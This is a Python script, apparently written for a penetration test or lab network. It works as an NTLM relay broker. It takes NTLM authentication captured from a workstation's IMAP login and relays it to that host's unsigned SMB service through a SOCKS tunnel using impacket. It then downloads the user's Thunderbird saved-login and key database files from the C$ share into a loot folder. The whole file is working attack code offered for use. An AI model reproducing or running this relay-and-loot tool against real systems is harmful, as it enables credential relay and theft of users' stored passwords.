#!/usr/bin/env python3
"""NTLM relay broker: IMAP capture -> WS02 SMB.

Run this on the attacker. It listens on TCP/1144 for the capture shim
(imap_capture.py) running on MAIL, which forwards the NTLM Type 1 / Type 3
messages pulled from WS02's IMAP authentication. The broker relays them to
WS02's SMB service (172.16.20.15:445), where SMB signing is disabled, and on
success downloads WS02's Thunderbird profile files.

SMB traffic is tunnelled through the SOCKS proxy on 127.0.0.1:1080.

Simple line protocol with the capture shim:
    <- TYPE1 <base64>      -> CHAL <base64>
    <- TYPE3 <base64>      -> OK   | NO <status>
"""

import base64
import os
import socket
import threading
import traceback

import socks

socks.set_default_proxy(socks.SOCKS5, "127.0.0.1", 1080)
socket.socket = socks.socksocket

from impacket.examples.ntlmrelayx.clients.smbrelayclient import SMBRelayClient
from impacket.ntlm import NTLMAuthNegotiate

LOOT_DIR = "/tmp/ws02-loot"


class Target:
    hostname = "172.16.20.15"
    port = 445
    scheme = "smb"
    netloc = "172.16.20.15:445"


class Config:
    smb2support = True
    remove_mic = False
    remove_target = False
    domainIp = "172.16.20.1"
    machineAccount = None
    machineHashes = ""


def recvline(conn):
    buf = b""
    while not buf.endswith(b"\n"):
        chunk = conn.recv(1)
        if not chunk:
            raise EOFError
        buf += chunk
    return buf.strip()


def download_profile(client):
    """Pull WS02's Thunderbird profile files once the relay authenticates."""
    shares = client.session.listShares()
    print("SHARES", [x["shi1_netname"][:-1] for x in shares], flush=True)

    files = ["logins.json", "key4.db", "cert9.db", "prefs.js"]
    roots = [
        "Users\\da-stephanie.lewis\\AppData\\Roaming\\Thunderbird\\Profiles\\"
        "p3xppadz.default-release\\",
        "Users\\stephanie.lewis\\AppData\\Roaming\\Thunderbird\\Profiles\\"
        "p3xppadz.default-release\\",
    ]
    for root in roots:
        try:
            for name in files:
                path = root + name
                os.makedirs(LOOT_DIR, exist_ok=True)
                local = os.path.join(LOOT_DIR, name)
                with open(local, "wb") as f:
                    client.session.getFile("C$", path, lambda b: f.write(b))
                print("DOWNLOADED", path, os.path.getsize(local), flush=True)
            break
        except Exception as e:
            print("PATHFAIL", root, repr(e), flush=True)


def handle(sock, addr):
    client = None
    try:
        print("capture connected", addr, flush=True)

        _, data = recvline(sock).decode().split(" ", 1)
        negotiate = base64.b64decode(data)
        NTLMAuthNegotiate().fromString(negotiate)  # sanity-parse the Type 1
        print("TYPE1", flush=True)

        client = SMBRelayClient(Config(), Target())
        if not client.initConnection():
            raise RuntimeError("SMB init failed")
        challenge = client.sendNegotiate(negotiate).getData()
        sock.sendall(b"CHAL " + base64.b64encode(challenge) + b"\n")

        _, data = recvline(sock).decode().split(" ", 1)
        auth = base64.b64decode(data)
        print("TYPE3", flush=True)

        _, status = client.sendAuth(auth)
        print("RELAY_STATUS", hex(status), flush=True)

        if status == 0:
            sock.sendall(b"OK\n")
            try:
                download_profile(client)
            except Exception:
                traceback.print_exc()
        else:
            sock.sendall(b"NO " + str(status).encode() + b"\n")
    except Exception as e:
        print("ERROR", repr(e), flush=True)
        traceback.print_exc()
    finally:
        try:
            sock.close()
        except Exception:
            pass
        if client:
            try:
                client.killConnection()
            except Exception:
                pass


def main():
    with socket.socket() as s:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("0.0.0.0", 1144))
        s.listen()
        print("broker listening 1144", flush=True)
        while True:
            conn, addr = s.accept()
            threading.Thread(target=handle, args=(conn, addr), daemon=True).start()


if __name__ == "__main__":
    main()
